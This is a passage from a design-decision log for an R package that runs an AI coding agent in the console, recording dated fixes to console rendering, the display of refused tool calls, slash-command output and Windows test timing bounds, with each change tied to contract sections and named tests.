    a run that ends other than idle finish the stream with `cut`, which writes all it received and
    ends the row with a dim `…`. An abort had flushed the held row as it was,
    `...cars are also the heaviest, so par`, which read as a garbled answer. (The first version
    dropped the word still held, to end at a whole word; that hid received text, the redactor's tail
    after an abort among it, and missed RStudio's abort, which `message_end` ends first.)
    Contract-visible: 04 section 7.14 (`render_markdown_stream()`'s row). Tests:
    test-console-render.R "a cut answer keeps what it received, the cut marked (visual review)", "a
    prompt or pause in a tool's evaluation ends partial lines on the console (D-188)";
    test-console-abort-stream.R "abort labels a redactor tail received after a pause without
    printing it twice"; test-stream-order.R "cancelling a streamed answer displays the complete safe
    partial tail", "cancellation flushes a held synthetic secret safely and only once".
  - What R code prints in the console margin (the `r` tool, `!code`) is shown as result rows: at
    column 4, escaped, dim and cut to the console width. The capture's sink was split, so
    `head(fuel)` rows, `tapply()` values and `[1] "      33 fuel.csv"` sat at column 0, the person's
    column, in ink (one tool block had rows at columns 0, 2 and 4), and the last read as R echoing
    the `› y` above it; R's width-100 output also wrapped hard to column 0. Now the sink is not
    split there and `eval_flush()` shows each new line through the writer below the evaluation. The
    cost: output shows per top-level expression (or before a notice), not per `cat()`; the model
    still gets all of it. Without the margin (Rscript, knitr) the split sink stays.
    Contract-visible: 04 section 15.10 IC-82, 03 section 6.17. Tests: test-console-message-stream.R
    "in the console margin what R code prints is dim rows at column 4, cut (visual review)";
    test-console-notice.R and test-console-process-launch.R (the r tool's output row).
  - A call's code row wider than the console is cut with `…`, as a diff row is, and `?` then shows
    the code whole: at column 4 a 57-character row overflowed a 60-column console and the terminal
    wrapped its end to column 0 (found re-capturing the fixes above). Contract-visible: 04
    section 15.10 IC-82, 03 section 6.17. Tests: test-console-fences.R "tool code shows on the tool
    line when it fits, else under its name, cut to the width"; test-console-ui.R "the detail view's
    keys read as the question's; it skips a fence shown above (D-243)".
  - A blank line of printed output is an empty row: `eval_echo()` styled every row, so at 256
    colours an empty line carried an empty grey SGR pair. Tests: test-console-message-stream.R "in
    the console margin what R code prints is dim rows at column 4, cut (visual review)".
  - The style table (`console_style()`, `console_background()`) is in `utils-conditions.R` (L0),
    beside `console_colors()` and `console_pad()`: the evaluator's display of printed output
    (`eval_echo()`, `eval-core.R`, L4) calls it, and from `console-render.R` (L5) that was a
    layering violation the layering test caught. Contract- visible: 03 section 3.2 (the file's row).
    Tests: test-arch-layers.R.
  - Rows are cut one at a time (`console_cut()`, L0): cli 3.6.6's `ansi_strtrim()` of a vector keeps
    shortening every row while any is too wide, so beside one cut row a row that fitted lost its
    last characters with no ellipsis (a call's code row lost its trailing `,` at 60 columns). The
    person's rows, code and diff rows, result rows, the flagged rows and printed output use it.
    Tests: test-console-render.R "a diff row wider than the console is cut, its spaces and sign kept
    (visual review)".
- Review fixes of Tasks 16-21 (2026-10-22):
  - The banner names what the console's key does: `Esc stops an answer` where the pause menu is not
    offered (RStudio, R.app, Rgui), `Ctrl-C pauses an answer` where it is; the live row said
    `esc stops` under a banner promising a pause, and in R.app the `c` meant for the promised menu
    became a prompt. Task 26 rewrites the banner. Tests: test-console-repl.R "the banner names the
    console's key; no pause is promised where none is (review)".
  - On the input band the live row's words take a band grey (`console_style()$band_dim`): `#6c6c6c`
    (256 colours `38;5;242`) on the light band and `#a8a8a8` (`38;5;247`) on the dark one, about
    4:1, where the one grey `#878787` was about 2.8:1 and 3.2:1. The transcript keeps its grey.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-input.R "on the input band the
    live row's words take the band's grey (review)".
- Task 25: a shaded input band where the background is known. A T REPL asks the terminal once, at
  its start: `ESC ] 11 ; ?` with DA1 after it as the sentinel, fd 0 read until DA1's reply or 250 ms
  in `stty -icanon -echo
  min 0 time 0` (`tty_query()`), the answer's colour dark below a luminance of 0.5, weighed as Codex
  weighs it (`background_reply()`); without an answer `COLORFGBG` decides as before. It is not asked
  below 256 colours (`NO_COLOR` too) or for TERM=linux. On the band readline reads at
  `\001<band>\002peter> \001\033[K\002` (and at `... ` and `+ `), and `\033[0m\033[K` follows every
  read, also at Ctrl-C; the lines the reader echoes after the prompt (a follow-up, the prompt
  editor's line) are on the band row by row (`console_band()`), as the live row and delivered steers
  were. The band is now a T console's only: `console_style()` asks `console_class()`, so where
  `COLORFGBG` is set a delivered steer is no longer shaded in RStudio's, Positron's or a Windows
  console, at TERM=dumb or in Rscript, and `console_live()` lost its class argument. Keys typed
  before or during the probe, which it reads with the replies (the plan said nothing of them), are
  the REPL reader's, read as the composer reads them: the lines they end are its next prompts, the
  rest a draft at the prompt's editor. Contract-visible: 04 sections 7.1, 7.14, 15.10 IC-76 and
  IC-82; 03 section 6.17. Tests: test-console-repl.R "a terminal's answer to OSC 11 names its
  background: BEL or ST, 2 or 4 digits (IC-82)", "a T REPL asks the background once at its start;
  else COLORFGBG decides (IC-82)", "keys typed before or during the probe are the reader's, never
  lost (IC-82)", "on the input band readline reads after the band's prompt, reset after (IC-82)",
  "no band for an unknown background, 16 colours, NO_COLOR, RStudio or Windows (IC-82)", "a terminal
  answering the probe has its prompt on the band, reset after reads (IC-82)"; test-console-render.R
  "console_style() gives the logo accents by depth and the band by background (D-245)";
  test-console-input.R "a draft a run left is edited at the prompt; Enter returns it as readline
  would".
- Steering review fixes (2026-10-22):
  - A queue line still held for the answer's text block when its steer is delivered is not written:
    the delivery (`› <text>`) says the same. This amends the queue-line bullet above: a held line
    shows only while its message still waits. In TERM=dumb five steers typed while an answer
    streamed took ten rows, each queue line right above its delivery and never on screen before. The
    held entries carry `drop` (a steer not on a CLI route); `console_on_queue_update()` drops them
    all at the first steer it delivers, as the loop takes every queued steer at once. Follow-up
    lines and a CLI route's steer stay, and a held steer's line still shows when a tool block starts
    before the boundary. Below verbosity 2 no delivery is drawn, and the line stays.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-typing.R "a line queued while an
    answer streams waits for its block to end (visual review)", "a held follow-up line stays; a held
    steer's shows before a tool (steering review)".
- Task 26: the run's status line names the model and the context left, and the banner is three dim
  lines. The line reads `done · fake-1 · 7 requests · 19.8k tokens · 98% context left`: the model of
  the run's last request (its usage row's `model`), then `console_context_left()`, the last
  request's prompt tokens against `compact_threshold()` of its model, where compaction starts (none
  on a CLI route, D-202), which `/context` adds under its total. A term whose value is unknown, and
  a cost not above 0, is left out (`$0.0000`, `unknown tokens` and `unknown cost` were noise);
  `format_cost()` is unchanged. Written as a notice, it wraps in the margin and sits at column 0
  where there is none (it had two fixed spaces). The banner:
  `gptr 1.0.0 · <model> · <mode> · .gptr/ found`, `objects: ` and up to six names (`/env` describes
  them), `/help lists commands · tab completes after @ ! / · ctrl-c twice leaves` with the keys
  bold, Positron's line in the same form, then a blank line; the tab only where the REPL completes,
  after `! /` in RStudio's console. The plan's fallback to the model's window is never reached, as
  `compact_threshold()` is finite wherever the window is known. The console calls
  `compact_threshold()` and `prompt_model()` as two contract edges. Contract-visible: 04
  section 15.10 IC-77 and the `compact_threshold()` row; 03 sections 6.17 and 10.1. Tests:
  test-console-render.R "the status line names the model and the context left; unknown terms go
  (IC-77)", "console_context_left() measures the last request against compact_threshold() (IC-77)";
  test-console-repl.R "the banner: dim lines at column 2 with the keys bold, then a blank line
  (NS-1)", "the banner names the console's key and promises nothing it lacks (review, Task 26)";
  test-console-commands.R "/cost, /context, /fork and /resume work on a session that ran".
- Cheat-sheet review (2026-10-23, sessions-7): a status line's reason has its line breaks, with the
  blanks around them, as one space, so curl's two-line error
  (`network error: Could not resolve host [h]:` / `Failed to connect ...`) stays on the line, where
  it showed `<U+000A>`; other control characters stay escaped. Contract-visible: 04 section 15.10
  IC-77. Tests: test-console-render.R "a reason's line breaks fold into one space; other controls
  stay escaped (sessions-7)".
- Cheat-sheet review (2026-10-23, console-3; a fifth backend change): at verbosity 1 (Rscript,
  knitr, Jupyter) a call refused before it ran reads
  `gptr: r not run: denied by the rule r(fn:writeLines)`, where it read `gptr: r
  failed` as if it had run. The end event of such a call (a `tool_call` hook's block, a permission
  denial, the run's abort; also a call served to a CLI route) carries `refused`, why; `is_error`,
  the transcript and the model's text are unchanged. A multi-line call's progress line ends
  `  (+N more lines)`, the approval's grammar (`console_more_lines()`). Contract-visible: 04
  section 10.4 `tool_execution_end` row. Tests: test-console-jupyter-progress.R "a refused call was
  not run; a multi-line call counts its other lines (console-3)"; test-console-render.R "verbosity 1
  says a refused call was not run and counts its code lines (console-3)"; test-agent-dispatch.R "the
  end of a refused call says why it did not run; an error's does not (console-3)"; test-mcp-server.R
  "the end of a served call that was refused says why it did not run (console-3)".
- Cheat-sheet review (2026-10-23, console-4): `/compact` reports its saving,
  `Conversation compacted: 5.7k -> 3.2k
  tokens.` (the automatic notice's counts; `Conversation compacted.` where one is unknown), where it
  said only that. Right after it `/context` shows the compaction request, the whole conversation
  plus the instruction, so it now says `Last request <id> (the compaction request):` and adds
  `  next request: about 3,180 tokens` (the entry's `tokens_after`), from which the context left is
  measured; it showed that request unlabelled, larger than the one before it. Contract-visible: 04
  section 15.10 IC-77; 03 sections 6.11 and 6.17. Tests: test-console-commands.R "/compact reports
  its saving and /context names the compaction request (console-4)".
- Review fixes of Tasks 22-27 (2026-10-23):
  - A refused call's result is one dim row at column 4, `not run · you declined`,
    `not run · you said: <text>` (cut to the width), `not run · denied by the rule r(fn:writeLines)`
    or `not run · blocked by a hook: <why>` (its end's `refused`, `the user` read as `you`), not a
    red `error:` of two or three rows worded for the model; red stays for calls that ran and failed.
    A denial with the person's text ends with `refused` `the
    user said: <text>` (`perm_refused()`, also for a served call), so verbosity 1 no longer prints
    the bare text as a reason. Contract-visible: 04 section 10.4 (`tool_execution_end`) and the
    `mcp_serve_exec()` edges. Tests: test-console-render.R "a refused call's result is one dim row
    that says it was not run (review)"; test-agent-dispatch.R "the model reads n <text> as the
    person's; the next call is asked (cheat-sheet review)".
  - After an abort, the text that arrived before it continues under a dim
    `received before the abort:` at the margin, one block with it, in the console's words; it was
    `[gptr] final received text:` at column 0 in ink, the last old `[gptr]` notice on the abort
    path. Contract-visible: none. Tests: test-console-abort-stream.R "abort labels a redactor tail
    received after a pause without printing it twice", "continuing a pause never adds an abort-tail
    label".
  - Where the probe gives the background's colour, the input band is Codex's fill, 4% black over a
    light background or 12% white over a dark one, in its nearest xterm-256 cell (cube or grey
    ramp), and its words a grey 4.5:1 against it (`band_cells()`; `background_reply()` keeps the
    colour as attr `rgb`). On Terminal.app's cream Novel profile the fixed 254 drew a lighter,
    cooler strip at about 1.05:1; it is now 187 (#d7d7af). #1c1c1c still gives 237; white gives 255
    (#eeeeee, Codex's #f5f5f5 being nearer it than 254). COLORFGBG keeps 254 and 237.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-render.R "a probed background's
    band is Codex's fill in its nearest cell (review)"; test-console-repl.R (the probe's answers and
    the pty band, 255 on white).
  - The background probe waits up to 1,500 ms for DA1 (`tty_query()`), which still ends it at once:
    an answer after 250 ms, over ssh or on a loaded machine, was typed at the first prompt
    (`peter> 11;rgb:ffff/ffff/ffff62;22chi` reached the model) and made the pty test of the band
    timing-dependent. The composer and the idle editor take a later answer out of what they read
    (`tty_unreply()`, which `repl_background()` shares). Contract-visible: 04 sections 7.1
    (`tty_query()`) and 15.10 IC-82. Tests: test-console-repl.R "a terminal answering the probe late
    still has the answer read by it (review)"; test-console-input.R "cursor keys and other sequences
    are dropped up to their final byte".
  - Keys typed before or during the background probe are read line by line (`console_line_text()`,
    which `console_ahead()` shares): each ended line is a next prompt of its own, the rest the
    draft. The composer's paste rule made them one message, so `hello` and `/exit` reached the model
    together and `/exit` never ran. The probe asks after the first-use setup (`repl_main()`), whose
    menu reads typed lines first, as before the probe. Contract-visible: 04 section 15.10 IC-82.
    Tests: test-console-repl.R "keys typed before or during the probe are the reader's, never lost
    (IC-82)".
  - The status line, the banner's rows, the mention line and a question's key rows wrap between
    whole terms (`console_terms()`, which the mention line's loop became): a row ends at a term and
    the next starts with the next one, never after a separator; a term wider than a row is cut. Word
    wrapping split `98% context left` from `left` whenever a dated API model id made the line wider
    than 80 columns, and left rows ending ` ·` at 60. `console_status_line()` returns the terms.
    Contract-visible: 04 section 15.10 IC-77 (run totals and the keys row). Tests:
    test-console-render.R "the status line wraps between whole terms, never after a separator
    (review)"; test-console-repl.R "the banner names the console's key and promises nothing it lacks
    (review, Task 26)"; test-console-ui.R "the keys are a row under the question, a and p only with
    a rule (D-243)"; test-console-interrupt.R (the pause menu's keys).
  - `/context` after `/compact` writes the next request's estimate as a ledger row,
    `  next request       ~3,848`, its value in the column of `total` and `context left`, `~`
    marking an estimate; it was the sentence `  next
    request: about 3,848 tokens` among them.
    Contract-visible: 04 section 15.10 IC-77, 03 section 6.17. Tests: test-console-commands.R
    "/compact reports its saving and /context names the compaction request (console-4)".
  - Positron's banner says `ctrl-c, then s, to steer`, the live row's words, which show beside it;
    it said `ctrl-c,
    then s, steers`. Contract-visible: 03 section 6.17. Tests: test-console-repl.R "in Positron the
    banner says typed text waits as R code (steering review)".
- Live dogfood fixes (Task 28, 2026-10-23): Task 31: code served to a CLI route during a live run
  shows what it prints, as the loop's `r` tool does: `mcp_serve_r()` tees for a depth-0 run with a
  human (a call without a run, P18's server, stays silent). The CLI routes showed only `+ x3`, where
  the native routes showed the code's output rows above it. Contract-visible: 04 section 5
  `eval_r()` row. Tests: test-mcp-server.R "code served in a live run shows what it prints, as the r
  tool does (Task 31)".
- Live dogfood fixes (Task 28, 2026-10-23): Task 33: the run status line names a built-in CLI's
  `default` as the full id the CLI gets (`console_cli_default()`, which `/model` and `/status` also
  use): on claude-cli and codex it said `done · default · 2 requests`. Contract-visible: 04
  section 15.10 IC-77. Tests: test-console-render.R "the status line names the model a CLI's default
  runs, as /status does (Task 33)".
- Live dogfood fixes (Task 28, 2026-10-23): Task 36: a sub-agent's start line is cut to the width
  before ` started`, which stays (`console_child_line(rec, text, keep)`): with Bedrock's model id,
  `▌ sub-agent 'Use the r tool to run
  m = mean...' #1 (versa-bedrock/us.anthropic.claude-opus-4-8) s…` at 100 columns, and at 80 the GPT
  and CLI lines too. Contract-visible: 04 section 15.10 IC-82. Tests: test-console-render.R "a
  sub-agent's started line cut to the width keeps its last word (Task 36)".
- Live dogfood fixes (Task 28, 2026-10-24): Task 41: where the terminal gave its background's
  colour, an accent under 3:1 against it is the default colour in bold and `dim` a grey 3:1 against
  it (`grey_against()`, which `band_cells()` uses for its 4.5:1 grey too). On Terminal.app's Ocean
  and Grass profiles the fixed grey and code blue were 1.3:1 to 1.6:1, the dim rows and inline code
  nearly invisible; the logo's colours stay wherever they pass. Contract-visible: 04 section 15.10
  IC-82. Tests: test-console-render.R "on a saturated background the accents and the grey keep 3:1
  against it (Task 41)".
- Final visual loop, round 1 (2026-10-24): Task 44: a run that ends in an error or at max_turns says
  why once, in its status line, whose status and reason wrap between words at column 2; the REPL
  prints no `Error:` notice for it (`console_state()$ended` names the session whose status line
  showed), and after any other error a blank row keeps the gap before the prompt. The max_turns
  reason is `the run stopped after <n> turn(s)`. Before, the status line cut the reason and the REPL
  repeated it in bold, glued to the next prompt. Contract-visible: 04 section 15.10 run totals.
  Tests: test-console-repl.R "a failed run says why once, whole, in its status line; the prompt
  keeps its gap".
- Final visual loop, round 1 (2026-10-24): Task 45: in truecolor the input band of a probed
  background is Codex's fill itself, `48;2;R;G;B`, with `band_dim` 4.5:1 against it; the nearest
  xterm-256 cell stays at 256 colours, and cells 254 and 237 for `COLORFGBG`. On tinted Terminal.app
  profiles the cell changed the paper's hue (Man Page: 222, an orange strip on yellow; Novel: 187,
  khaki), while the accents were already 24-bit. Contract-visible: 04 section 15.10 IC-82. Tests:
  test-console-render.R "a probed background's band is Codex's fill in its nearest cell (review)".
- Final visual loop, round 1 (2026-10-24): Task 52: a console question's answer is read on the input
  band, as the REPL's prompts are (`band_read()`, shared by the REPL reader, `console_ask()` and
  `ui_console_read()`; a secret is read off it): `› y`, `› 1` and `› c` were plain while a delivered
  steer, `peter[edits]> ...` and the live row's draft were banded, against IC-82's one look for
  everything the person writes. Only T consoles change. Contract-visible: 04 section 15.10 IC-82.
  Tests: test-console-ui.R "a T console's answers are read on the input band, as its prompts are
  (visual round 1)".
- Final visual loop, round 2 (2026-10-24): Task 57: a run's status with its reason is on rows of its
  own, the run's terms from the row below, and an error's rows are red, as a tool's error row;
  `done` and a bare status (`aborted`) keep one dim row. A failed run's block was the dim grey of
  `done`, and the reason's last words ran on into the terms (`... port 443 · fake-1 · 3 requests`).
  Contract-visible: 04 section 15.10 run totals. Tests: test-console-repl.R "a failed run's reason
  is red, on rows of its own above the terms (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 59: the markdown renderer's `write(delta)` runs
  under `suspendInterrupts()`: `process()` holds the rest of a delta in a local variable while it
  writes a row, so a SIGINT (a D console's Ctrl-C) that unwound `write()` from a row's output
  dropped it, and after [a] `received
  before the abort:` showed `would Eigh…` for `would be. Eight-cylinder`. Contract-visible: 04
  section 7.14's `render_markdown_stream()` row. Tests: test-console-render.R "an interrupt while a
  row is written loses none of its delta (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 60: a sub-agent's started and done lines are rows of
  the block of the `r` call that runs them (`console_child_line()` opens a `tool` block while a tool
  runs on the stack): the lines opened a notice block, so a blank row came before them and another
  between the call's printed value and its result line. Contract-visible: 04 section 15.10 IC-82
  (tool calls). Tests: test-console-render.R "a sub-agent's rows are the block of the r call that
  runs them (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 61: a sub-agent's done line keeps
  ` done (k/N) · <n> turn(s) · <s>
  s` whole, as the started line keeps ` started` (Task 36), and its label is cut; a failed line is
  cut from its reason as before. At 60 columns `#1 done · 1 turn · 4…` lost its time.
  Contract-visible: 04 section 15.10 IC-82. Tests: test-console-render.R "a sub-agent's started line
  cut to the width keeps its last word (Task 36)".
- Final visual loop, round 2 (2026-10-24): Tasks 62 and 69: in the console margin a slash command's
  output ends with a blank row before the next prompt (`console_command()`, once for every command),
  as a run's status line does; `/help`, `/context` and `/compact` ran into the next `peter>` row,
  and with the blank row only after output of several rows `/compact`'s one-row result, under its
  progress notice, still did (Task 69). `/compact` and the automatic notice say
  `<before> to <after> tokens`, and the progress notice `Compacting conversation…` with the
  console's ellipsis. Contract-visible: 04 sections 10.2 kind 10, 15.10 run totals; 03 section 6.11.
  Tests: test-console-commands.R "a command's output ends with a blank row before the next prompt
  (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 63: `/help` sets its names bold, its keys lower case
  as the banner does (`enter`, `tab`, `up`, `ctrl-c`), every description starting lower case (an
  acronym stays), and wraps a description never inside a usage (`/mode [plan|...]`), a key and its
  word (`s steer`) or the last two words (U+00A0 while `formatDL()` wraps, spaces after);
  `/permissions`' usage is `[<verb> <rule>] (allow, ask,
  deny or remove)`, which fits the column at 60. A handler may return a `cli_ansi_string`, escaping
  its untrusted parts itself (`/help` the specs' names and descriptions), which prints with its
  styles. Contract-visible: 04 section 10.2 kind 10. Tests: test-console-commands.R "/help lists the
  commands and the input syntax", "/help's keys follow the console, as the banner does (review of
  Tasks 22-27)", "in the console margin command output wraps inside it; listings fit its width".
- Final visual loop, round 2 (2026-10-24): Task 64: the REPL's last `[gptr] ...` notices speak the
  banner's words, dim at column 2, keys bold: `ctrl-c again leaves · /exit`, `interrupted`,
  `timed out`, `aborted · the
  session is kept`,
  `<n> background session(s) wait(s) for approval · the next prompt or gptr_wait() asks`, and the
  queued message's delivery error in red. At the idle prompt
  `[gptr] press Ctrl-C again to leave gptr, or type
  /exit` sat in ink between two prompt rows. Contract-visible: 04 section 15.10 (the kept list).
  Tests: test-console-repl.R "Ctrl-C at the prompt prints a hint; twice in a row leaves",
  "background sessions that wait for approval are announced once (IC-57)"; test-console-interrupt.R,
  test-console-typing.R (their notices).
- Final visual loop, round 2 (2026-10-24): Task 65: the approval's `?` view calls the agent peter,
  as the console does (`peter wants to use r`, `n no (type n <what to do instead> to tell peter)`; a
  sub-agent keeps its name), its first row bold as the ask's question, its `reason:` and
  `flagged calls:` rows and flags dim as the ask's flag. The RStudio dialog shows the same text.
  Contract-visible: 04 section 15.10 (the `?` view). Tests: test-console-ui.R "a flag has one shape
  in the ask and in ?, in the console's words (visual round 1)" and the tests naming its first row
  and keys.
- Final visual loop, round 2 (2026-10-24): Task 66: at verbosity 1 a run that ends in a condition
  its caller sees (`error`, `blocked`, `budget`, `max_turns`, as `gateway_signal()` raises) writes
  `gptr: <status> · <terms>`, the reason left to R's error; a script blocked for approval wrote the
  same long reason in the not-run line, the progress line and the error. Contract-visible: 04
  section 15.10 run totals. Tests: test-console-render.R "at verbosity 1 a run ending in a condition
  leaves its reason to it (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 67: a steer's queue line still held when its run
  ends is dropped at `agent_end`, before the status line, as at its delivery: the kept list, the
  next prompt's echo or the next run's delivery names it. After [a] TERM=dumb wrote the held
  `↳ steer · <text>` under `received before the
  abort:`, two rows above `↳ kept in history ↑ · <text>`. Contract-visible: 04 section 15.10 IC-82
  (queue lines). Tests: test-console-typing.R "a steer held during an answer that the abort drops
  shows once, kept (visual round 2)".
- Final visual loop, round 2 (2026-10-24): Task 68: the lines a D console routes
  (`console_typed_route()`) lose a cursor key's escape sequence (CSI, SS3), as the composer drops
  one (Task 16), and a line that was only that is dropped: Up then a paste reached the agent as
  `<U+001B>[Ap1 first line`. Contract-visible: 04 section 15.10 IC-76 (a follow-up is the next
  prompt). Tests: test-console-typing.R "a cursor key typed while a run works is no part of a line
  (visual round 2)".
- Final visual loop, round 3 (2026-10-24): Task 70: the pause menu's [b] writes its status as dim
  terms (`console_terms()`), `in the background (experimental, ?"gptr-background")` and
  `!!gptr::gptr_wait(gptr::
  gptr_last()) continues it here`, the parenthesis in place of P21's notice, which the menu muffles:
  the notice's two sentences sat above the row in their own voice, and at 60 columns the row ended
  in the separator. Contract-visible: 04 section 15.10 (the pause menu's [b]). Tests:
  test-console-interrupt.R "[b]ackground hands a foreground run to bg.register (P21) and resumes";
  test-console-repl.R "a terminal: a run sent to the background shows again while the console waits
  for it".
- Final visual loop, round 3 (2026-10-24): Task 72: a sub-agent's started and done lines cut its
  label's name first (`console_child_line()`), inside its quotes, so its run tag (` #1`), the
  started line's model and the outcome stay whole and one sub-agent's two lines read as a pair; and
  a cut row never leaves a blank before its ellipsis (`console_cut()`). At 60 columns the started
  line was `'count the cars in fuel' #1 (kid/kid-…
  started`, the done line `'count the cars in fuel'… done`, `#1` lost. Contract-visible: 04
  section 15.10 IC-82 (the agent row). Tests: test-console-render.R "a sub-agent's started line cut
  to the width keeps its last word (Task 36)", "a diff row wider than the console is cut, its spaces
  and sign kept (visual review)".
- Final visual loop, round 3 (2026-10-24): Task 73: `/compact` and the automatic notice say
  `compacted ·
  <before> to <after> tokens` (`console_compacted()`), bare `compacted` where a count is unknown,
  the progress notice `compacting…`, all dim as the status line, and `/compact`'s other results are
  its terms too (`not
  compacted · cancelled`, `interrupted`, `already compacting`, `nothing to compact yet`); it wrote
  `Compacting
  conversation…` and `Conversation compacted: 5.6k to 4.1k tokens.` in ink. Contract-visible: 04
  section 15.10 (run totals, `/compact`), 03 section 6.11. Tests: test-compaction-acceptance.R,
  test-compaction-wait.R (their notices and results), test-console-commands.R "/compact reports its
  saving and /context names the compaction request (console-4)", test-console-render.R (the
  automatic notice).
- Final visual loop, round 3 (2026-10-24): Task 74: a queue line joins its message's lines with a
  blank and is one row cut with the ellipsis, as the live row's queue view (`console_person_rows()`
  joins the lines of every held line, the kept list's too, which keeps its three rows); the delivery
  still shows the text whole. A pasted steer held in TERM=dumb was `↳ steer · first pasted line`,
  then `  second pasted line` at column 2, under the glyph. Contract-visible: 04 section 15.10 IC-76
  (queued messages). Tests: test-console-typing.R "a steer of two lines held in D is one queue row,
  delivered whole (visual round 3)", "the person's line is on the band; a queue line is dim and cut
  to one row (D-245)".
- Final visual loop, round 3 (2026-10-24): Task 75: `eval_r()` records and muffles every warning
  and, teed, shows it as it comes, `Warning: <text>`, at column 4 among the output in the console
  margin (`eval_echo()`), else on stderr: R deferred it to its top level, which the console reaches
  only after `/exit` (`Warning message: In
  eval(expr, st$envir) : a warning`, naming the evaluator), and a run only when it ends.
  Contract-visible: 04 sections 7.9 `eval_r()`, 15.10 IC-82 (what the code prints); 03 section 6.17.
  Tests: test-console-repl.R "a !code warning shows before the next prompt, none left for R's top
  level".
- Final visual loop, round 3 (2026-10-24): Task 78: the text a record held at the pause menu
  continues under `received
  before the abort:` also when the abort's cut writes it (`console_abort_held()`, from
  `console_on_message_end()` and `console_render_pause()` where the renderer still holds text,
  `md$holds()`), once a record; the label came only with a delta after the menu, so a held row the
  redactor had passed printed under `› a` alone, as if the model answered after the abort. [b] keeps
  its bare cut row. Contract-visible: none. Tests: test-console-abort-stream.R "an abort's cut row
  is labelled once though no delta follows the menu (visual round 3)".
- Final visual loop, round 3 (2026-10-24): Task 79: in the console margin a `!` block follows one
  rule: R's message is a row of the output at column 4 (`eval_on_message()` echoes and muffles it,
  gptr's own notices excepted), the error is red there, `Error: <text>`, and a block that showed
  anything ends with a blank row, as a command's output does (`repl_passthrough()`). The message was
  at column 0 in R's stderr, the output at 4, the error at 2, and the next prompt came right under
  it. Contract-visible: 04 sections 7.9 `eval_r()`, 15.10 IC-82; 03 section 6.17. Tests:
  test-console-repl.R "a !code block's rows share one margin and end with a blank row (visual
  round 3)".
- Final visual loop, round 3 (2026-10-24): Task 82: `/exit` while a background session runs says so
  in the banner's words, dim (`1 background session still runs · gptr_wait(gptr_last()) shows it`),
  and a background session's end noticed at R's prompt starts on a row of its own, dim, named by its
  first prompt (`background session 'go bg'
  done`, else its status and reason): it was
  `Background session sae8b90edfe finished with status idle.` on the `>` row, 20 s after an `/exit`
  that said nothing. Contract-visible: 04 section 15.10 (the pause menu's [b]). Tests:
  test-console-commands.R "/exit, /quit and /q end the REPL"; test-agent-background.R "gptr_cancel()
  aborts a background session and releases its job".
- Amended by D-296 (F-93): the person's own `!code` output, messages and warnings print as R prints
  them, live and at R's width; only the error row and the closing blank row use the margin.

## D-246 - Tests: Windows timing bounds that a cold start or a stalled runner cannot meet (2026-10-21)
- Rule: a Windows writer case that needs a lazily started writer to deliver sets
  `gptr.stdin_timeout = 20`, the budget of the Windows duplex and cancellation cases
  (helper-proc-backpressure.R, 2654a21), instead of 2: `rw_child_case()`
  (helper-proc-writer-runtime.R; native-09 cases ordered, failed, shutdown, orphan, binary, acl),
  whose binary case no longer admits the writer first under its own 2 s (35536d4), and the
  idle-writer cases, whose write past the two-writer cap first retires an idle writer:
  `warm_idle_child_case()` (native-05, its third write), `idle_child_case()` (native-06) and
  `idle_restart_child_case()` (native-08, without its 2 s bounds on the third and later writes).
  Only the no-reader timeout cases (native-04, native-09), the base-only cold controls and the
  deterministic IC-60 tests keep 2 s. IC-60's window opens when the write is queued, before the lazy
  writer starts, so each case needed any retirement (`kill_all()`, taskkill included), writer cold
  start (Rscript actor and PowerShell ACL verifier) and the first ACK within 2 s. On hosted
  windows-latest (2026-10-12 to 2026-10-21) a production writer cold start took p50 0.65 s, p99 1.97
  s and at most 5.24 s (437 witnesses, 7 of them cut off before readiness by a 2 s window), and
  readiness to the first ACK p50 0.05 s, at most 0.57 s (166 base-only controls). Five cases in four
  jobs timed out with accepted_bytes 0 after startups of 1.41 to 2.09 s with the writer alive
  (c5a2b8e, bc13aba, fa64ef2, 176a3a2 in PR #61 run 39580403671), and on 7cfd543 (Windows-check
  run 39617294666) native-06 and native-08 did so after a retirement: native-06's writer started
  1.08 to 1.66 s after the write was queued (the retirement plus start preparation); the 72
  delivered idle-case third writes took 0.65 to 1.28 s. 20 s is about 3.4 times 5.81 s, the largest
  cold start (5.24 s) plus the largest readiness-to-ACK (0.57 s), 2.7 to 2.9 times with that
  interval added, and leaves a stall inside the 30 s case deadline, within which a starved write
  still fails; the writer's own ACL wait follows the same limit.
- Rule: "many hunks render in linear time" (test-tool-diff.R, P10 Task 3) bounds the diff's CPU time
  (`user.self + sys.self`) at 5 s instead of its wall time: a stalled hosted runner took 11.4 s once
  in 205 Windows runs while the code needs 1.3 to 1.9 s there and is linear (2.0 times per
  doubling); CPU time still fails superlinear work.
- Contract-visible: none (IC-60 and the 60 s `gptr.stdin_timeout` default unchanged).
- Tests: helper-proc-writer-runtime.R `rw_child_case()`; test-proc-writer-idle-boundary.R (now "...
  a third write", also in dev/ci/optional-integrations.R), test-proc-writer-idle-slots.R and
  test-proc-writer-retirement.R; test-tool-diff.R "many hunks render in linear time". Evidence:
  progress/fixes.md Tasks CI-79, CI-80 and CI-85.

## D-247 - P26 One honest size for every object (2026-10-21)
- Rule: `env_snap_size(x, home, shared)` (new L0 file `utils-size.R`) is the one size: the workspace
  snapshot and its `<workspace>` and changes lines, `gptr_describe()` headers (now also of
  environments, R6 objects, functions, formulas, lm/glm, ggplot and patchwork), the overwrite note
  and `gptr.protect_size`, `$values`, the value policy and `gptr.values_max_bytes`, `dot_facts()`,
  `value_ref`, fan-out facts, the `gptr.artifact_max_bytes` gate, and checkpoint images (held bytes,
  `gptr.undo_max_bytes`; `gptr_checkpoints()` `held_mb` and `disk_mb` count 2^20 bytes a megabyte,
  as the other surfaces, not 1e6; capture plans read the snapshot's sizes against
  `gptr.undo_capture_max`). It walks attributes (S4 slots, S7 properties), list elements, closure
  environments and environment bindings (no promise forced, no active binding called) and counts R's
  allocation of each part once by address and each string once by content: a vector its header and
  elements at its stored length (`object.size()`; `length()` dispatches: survival's `Surv` reports
  its rows, `bit::bit()` its bits; a compact sequence its serialized state), an environment 56 bytes
  a binding, an attribute 56. Not counted: code (a closure's formals, body and srcref, whose srcfile
